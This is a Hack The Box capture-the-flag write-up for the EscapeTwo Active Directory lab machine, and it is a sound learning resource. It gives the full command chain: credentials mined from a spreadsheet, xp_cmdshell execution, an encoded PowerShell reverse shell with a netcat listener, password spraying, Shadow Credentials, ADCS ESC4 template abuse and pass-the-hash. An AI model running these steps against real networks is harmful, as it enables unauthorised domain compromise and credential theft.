# EscapeTwo — Hack The Box

<p align="left">
  <img src="../assets/escapetwo/00-card.png" alt="EscapeTwo HTB machine card" width="650">
</p>

| | |
|---|---|
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **OS** | Windows (Active Directory) |
| **Domain** | sequel.htb |
| **Key techniques** | Hidden `.xlsx` credentials (`sharedStrings.xml`), MSSQL SQL-auth login, `xp_cmdshell`, plaintext creds in an unattended-install file, password spraying, WriteOwner ACL abuse, Shadow Credentials, ADCS ESC4, PKINIT, Pass-the-Hash |

---

## TL;DR

EscapeTwo is an assumed-breach box: starting creds for `rose` lead to
a readable SMB share holding two spreadsheet files. One of them hides
plaintext credentials — including the `sa` SQL login — inside its raw
XML, not visible in the spreadsheet itself. Logging into MSSQL as
`sa` and enabling `xp_cmdshell` gets a shell as `sql_svc`, and an
unattended-install config file on disk leaks more plaintext
credentials. A password spray with everything collected so far lands
WinRM as `ryan`. From there, BloodHound shows `ryan` holds
**WriteOwner** on `ca_svc`; taking ownership and granting itself
`GenericAll` opens the door to a **Shadow Credentials** attack,
recovering `ca_svc`'s NT hash without touching its real password.
`ca_svc` turns out to be a member of **Cert Publishers**, which has
dangerous permissions on a certificate template — **ADCS ESC4** —
letting it rewrite the template, request a certificate as
Administrator, and authenticate via PKINIT straight to the domain's
NT hash.

---

## Enumeration

```bash
nmap -p- -T4 10.129.2.184
```

![full TCP port scan — standard AD DC ports plus 1433/tcp MSSQL](../assets/escapetwo/01-nmap-full.png)

A standard Domain Controller port set (Kerberos, LDAP, SMB, WinRM,
RPC) plus **1433/tcp — MSSQL**, which immediately stands out as the
most interesting extra attack surface on an otherwise textbook DC.

```bash
nmap -p- -sV -T4 10.129.2.184
```

![version scan confirming MSSQL 2019 15.00.2000, domain sequel.htb](../assets/escapetwo/03-nmap-version.png)

**Microsoft SQL Server 2019 15.00.2000**, domain `sequel.htb`, DC
hostname `DC01`.

### SMB enumeration with the assumed-breach credentials

Starting creds: `rose:KxEPkKe6R8su`.

```bash
nxc smb 10.129.2.184 -u 'rose' -p 'KxEPkKe6R8su' --shares
```

![nxc smb --shares — a non-default "Accounting Department" share, READ](../assets/escapetwo/02-smb-shares.png)

Alongside the usual default shares, a non-standard one:
**`Accounting Department`** (READ).

```bash
nxc smb 10.129.2.184 -u 'rose' -p 'KxEPkKe6R8su' --users
```

![nxc smb --users — domain users list](../assets/escapetwo/06-smb-users.png)

Domain users: `Administrator`, `Guest`, `krbtgt`, `michael`, `ryan`,
`oscar`, `sql_svc`, `rose`, `ca_svc`.

### Hidden credentials in an .xlsx file

```bash
smbclient //10.129.2.184/'Accounting Department' -U 'rose'
# get accounting_2024.xlsx
# get accounts.xlsx
```

![downloading both spreadsheet files from the share](../assets/escapetwo/04-smb-get-xlsx.png)

Both files open cleanly in a spreadsheet viewer with no obviously
sensitive content, but an `.xlsx` is just a ZIP archive — unzipping it
exposes the underlying XML, and text that was ever typed into the
sheet survives in `xl/sharedStrings.xml` as plaintext, independent of
whatever currently shows in the cells themselves:

```bash
unzip accounts.xlsx
cat xl/sharedStrings.xml
```

![sharedStrings.xml holding plaintext First Name / Last Name / Email / Username / Password columns](../assets/escapetwo/05-sharedstrings-creds.png)

Credentials recovered:

```
angela / 0fwz7Q4mSpurIt99
oscar  / 86LxLBMgEWaKUnBG
kevin  / Md9Wlq1E5bZnVDVo
sa     / MSSQLP@ssw0rd!
```

`sa` doesn't appear in the domain user list from `nxc smb --users`
above — this is a **SQL Server Authentication** account, local to
the MSSQL instance, not a domain account.

---

## Foothold — MSSQL → xp_cmdshell → reverse shell

### SQL Server Authentication vs. Windows Authentication

```bash
impacket-mssqlclient sa@10.129.2.184 -windows-auth
```

![login failure — "untrusted domain", because sa is a SQL-auth account, not Windows auth](../assets/escapetwo/07-mssql-windows-auth-fail.png)

`-windows-auth` fails with `Login failed... untrusted domain` — wrong
authentication mode for a SQL-auth-only account. Dropping the flag
authenticates `sa` directly against the SQL Server itself:

```bash
impacket-mssqlclient sa@10.129.2.184
```

![successful SQL authentication as sa — dbo@master](../assets/escapetwo/08-mssql-sa-login.png)

### Enabling xp_cmdshell

```sql
EXEC sp_configure 'show advanced options', '1'
RECONFIGURE
EXEC sp_configure 'xp_cmdshell', '1'
RECONFIGURE
```

![enabling xp_cmdshell via sp_configure](../assets/escapetwo/10-xp-cmdshell-enable.png)

```sql
EXEC xp_cmdshell 'whoami'
```

![xp_cmdshell whoami confirming sequel\sql_svc](../assets/escapetwo/09-xp-cmdshell-whoami.png)

Command execution as `sequel\sql_svc`.

### Reverse shell

A base64-encoded PowerShell TCP reverse shell (UTF-16LE) avoids the
nested-quote escaping problems of passing a raw one-liner through
SQL → `cmd.exe` → PowerShell:

![revshells.com — PowerShell #3 (Base64), IP 10.10.14.194, port 9001](../assets/escapetwo/12-revshells-generator.png)

```sql
EXEC xp_cmdshell 'powershell -e <BASE64_ENCODED_REVERSE_SHELL>'
```

![the base64-encoded payload sent through xp_cmdshell](../assets/escapetwo/11-revshell-payload-sent.png)

```bash
nc -lvnp 9001
```

![reverse shell caught as sequel\sql_svc](../assets/escapetwo/13-shell-caught-sql-svc.png)

### Plaintext creds in an unattended SQL install

Exploring the filesystem on the reverse shell turns up the SQL Server
unattended-install configuration file, with plaintext service account
and `sa` credentials baked in:

```powershell
type C:\SQL2019\ExpressAdv_ENU\sql-Configuration.INI
```

![sql-Configuration.INI — SQLSVCACCOUNT, SQLSVCPASSWORD, SAPWD in plaintext](../assets/escapetwo/15-sql-configuration-ini.png)

```
SQLSVCACCOUNT="SEQUEL\sql_svc"
SQLSVCPASSWORD="WqSZAF6CysDQbGb3"
SAPWD="MSSQLP@ssw0rd!"
```

### Password spray

```powershell
net user
```

![net user on the DC — full domain account list](../assets/escapetwo/16-net-user.png)

Spraying every username against every password collected so far:

```bash
nxc smb 10.129.2.184 -u users.txt -p passwords.txt --continue-on-success
```

![password spray hits — oscar, rose (known), ryan, sql_svc](../assets/escapetwo/18-spray-hits.png)

Hits: `oscar:86LxLBMgEWaKUnBG`, `rose:KxEPkKe6R8su` (already known),
`sql_svc:WqSZAF6CysDQbGb3`, and **`ryan:WqSZAF6CysDQbGb3`** — a new
hit, `ryan` reusing `sql_svc`'s password.

```bash
nxc winrm 10.129.2.184 -u ryan -p WqSZAF6CysDQbGb3
```

![nxc winrm — Pwn3d! for ryan](../assets/escapetwo/19-winrm-check-pwn3d.png)

```bash
evil-winrm -i 10.129.2.184 -u ryan -p 'WqSZAF6CysDQbGb3'
```

![user flag as ryan](../assets/escapetwo/20-user-flag.png)

```
C:\Users\ryan\Desktop\user.txt
05d6fca5b4675f0a56707f658e1579ad
```

---

## Privilege Escalation — WriteOwner → Shadow Credentials → ADCS ESC4

### BloodHound

```bash
bloodhound-python -u rose -p 'KxEPkKe6R8su' -ns 10.129.2.184 -d sequel.htb -c All
```

![BloodHound collection — Kerberos TGT request fails without /etc/hosts, falls back to NTLM](../assets/escapetwo/14-bloodhound-run.png)

Without a `dc01.sequel.htb` entry in `/etc/hosts`, the Kerberos TGT
request fails and BloodHound falls back to NTLM — collection still
completes fine either way.

![ryan has WriteOwner on ca_svc](../assets/escapetwo/21-bloodhound-writeowner.png)

`ryan` holds **WriteOwner** on `ca_svc`.

### Taking ownership and granting GenericAll

WriteOwner alone isn't enough to pull Shadow Credentials — it only
lets you become the object's owner. Taking ownership first, then
granting the new owner `GenericAll`, is what actually opens up write
access:

```bash
bloodyAD --host 10.129.2.184 -d sequel.htb -u ryan -p 'WqSZAF6CysDQbGb3' set owner ca_svc ryan
```

![taking ownership of ca_svc](../assets/escapetwo/22-bloodyad-set-owner.png)

```bash
bloodyAD --host 10.129.2.184 -d sequel.htb -u ryan -p 'WqSZAF6CysDQbGb3' add genericAll ca_svc ryan
```

![granting ryan GenericAll on ca_svc](../assets/escapetwo/23-bloodyad-genericall.png)

### Shadow Credentials

```bash
certipy-ad shadow auto -u ryan@sequel.htb -p 'WqSZAF6CysDQbGb3' -account ca_svc -dc-ip 10.129.2.184
```

![Shadow Credentials attack recovering ca_svc's NT hash](../assets/escapetwo/24-certipy-shadow-auto.png)

Recovers `ca_svc`'s NT hash (`3b181b914e7a9d5508ea1e20bc2b7fce`)
without resetting its actual password or touching its existing
session.

### Finding ESC4

```bash
certipy-ad find -u ca_svc@sequel.htb -hashes 3b181b914e7a9d5508ea1e20bc2b7fce -dc-ip 10.129.2.184 -vulnerable -stdout
```

![certipy find flagging ESC4 on DunderMifflinAuthentication](../assets/escapetwo/25-certipy-find-esc4.png)

The `DunderMifflinAuthentication` template is vulnerable to **ESC4**:

![template permissions — Cert Publishers has Full Control / WriteOwner / WriteDacl](../assets/escapetwo/26-esc4-template-perms.png)

`Cert Publishers` has Full Control, WriteOwner, and WriteDacl on the
template, and `ca_svc` — as the CA's own service account — is a
member of `Cert Publishers`.

### ESC4 abuse

Getting the domain SID (no DCSync needed, `ca_svc` already has enough
rights for a plain lookup):

```bash
impacket-lookupsid sequel.htb/ryan:'WqSZAF6CysDQbGb3'@10.129.2.184
```

![resolving the domain SID](../assets/escapetwo/27-domain-sid-lookup.png)

```
Domain SID: S-1-5-21-548670397-972687484-3496335370
```

Administrator's SID is the domain SID plus `-500`.

The box runs an automatic script that periodically reverts the
template's configuration back to its safe default — the same pattern
that resets `xp_cmdshell` elsewhere on this box. Rewriting the
template and requesting the certificate have to happen back-to-back,
with no gap, or the window closes before the request lands:

```bash
certipy-ad template -u ca_svc@sequel.htb -hashes 3b181b914e7a9d5508ea1e20bc2b7fce -template DunderMifflinAuthentication -write-default-configuration -dc-ip 10.129.2.184

certipy-ad req -u ca_svc@sequel.htb -hashes 3b181b914e7a9d5508ea1e20bc2b7fce -dc-ip 10.129.2.184 -target dc01.sequel.htb -ca sequel-DC01-CA -template DunderMifflinAuthentication -upn administrator@sequel.htb -sid S-1-5-21-548670397-972687484-3496335370-500
```

![rewriting the template's configuration and requesting a certificate as Administrator](../assets/escapetwo/28-esc4-template-and-req.png)

`-upn` together with `-sid` was required here — `-upn` alone wasn't
enough, most likely due to strong certificate mapping.

### PKINIT → Pass-the-Hash

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.2.184
```

![PKINIT authentication with the certificate, recovering Administrator's NT hash](../assets/escapetwo/29-certipy-auth-nthash.png)

```
NT hash: 7a8d4e04986afa8ed4060f75e5a0b3ff
```

```bash
evil-winrm -i 10.129.2.184 -u administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff
```

![pass-the-hash as Administrator](../assets/escapetwo/30-evil-winrm-pth.png)

```
C:\Users\Administrator\Desktop\root.txt
09c4306da670560c7d675c2fd6ae705b
```

![root flag](../assets/escapetwo/31-root-flag.png)

---

## Lessons Learned

- An `.xlsx` (or any Office Open XML format) doesn't need to be
  password-protected to hide secrets — deleting a value from the
  visible sheet doesn't scrub it from the archive's underlying
  `sharedStrings.xml`. Always unzip and grep a spreadsheet pulled from
  a share, don't just open it.
- A found account that doesn't appear in the domain user list is a
  strong signal it's SQL Server Authentication, not a Windows/domain
  account — drop `-windows-auth` for those.
- Credential reuse keeps paying off across completely different
  trust boundaries on this box: an unattended-install config leaking
  a service account's password, which then turns out to also be a
  domain user's (`ryan`) password.
- WriteOwner is a two-step ACL abuse, not a one-step one: take
  ownership first, then grant yourself the actual permission
  (`GenericAll`) you need before Shadow Credentials or a password
  reset becomes possible.
- ADCS ESC4 means the template's own ACL is the vulnerability — any
  principal with Full Control/WriteOwner/WriteDacl on a template can
  rewrite it into something exploitable, then request a cert as
  anyone.
- When a box auto-reverts a configuration on a timer, treat the write
  and the action that depends on it as one atomic step — run them
  back-to-back rather than inspecting output in between.

---

## Gotchas

- `impacket-mssqlclient user@IP -windows-auth` against a SQL-auth-only
  account (like `sa`) fails with `Login failed... untrusted domain` —
  drop the flag entirely for these accounts.
- `bloodhound-python`'s Kerberos TGT request fails without a
  `/etc/hosts` entry for the DC's FQDN, but it silently falls back to
  NTLM and the collection still completes.
- WriteOwner alone doesn't grant write access to an object — taking
  ownership is only step one; a follow-up ACE grant (`GenericAll`) is
  needed before Shadow Credentials works.
- ESC4 template rewrites can get silently reverted by an automated
  reset script — if `certipy-ad req` fails with
  `CERTSRV_E_SUBJECT_DNS_REQUIRED` despite correct syntax, it's
  probably a timing issue, not a mistake in the command.
- `certipy-ad req` needed `-upn` together with `-sid` here — `-upn`
  alone wasn't sufficient, likely due to strong certificate mapping
  enforcement.

---

## Tools used

- `nmap`
- `nxc` (NetExec)
- `smbclient`
- `impacket-mssqlclient`
- `impacket-lookupsid`
- `bloodhound-python`
- `bloodyAD`
- `certipy-ad`
- `evil-winrm`

---

**Machine:** [Hack The Box — EscapeTwo](https://www.hackthebox.com/machines/escapetwo)

---

**Live version:** [read this write-up on my blog](https://debasjan.github.io/writeups/escapetwo/)
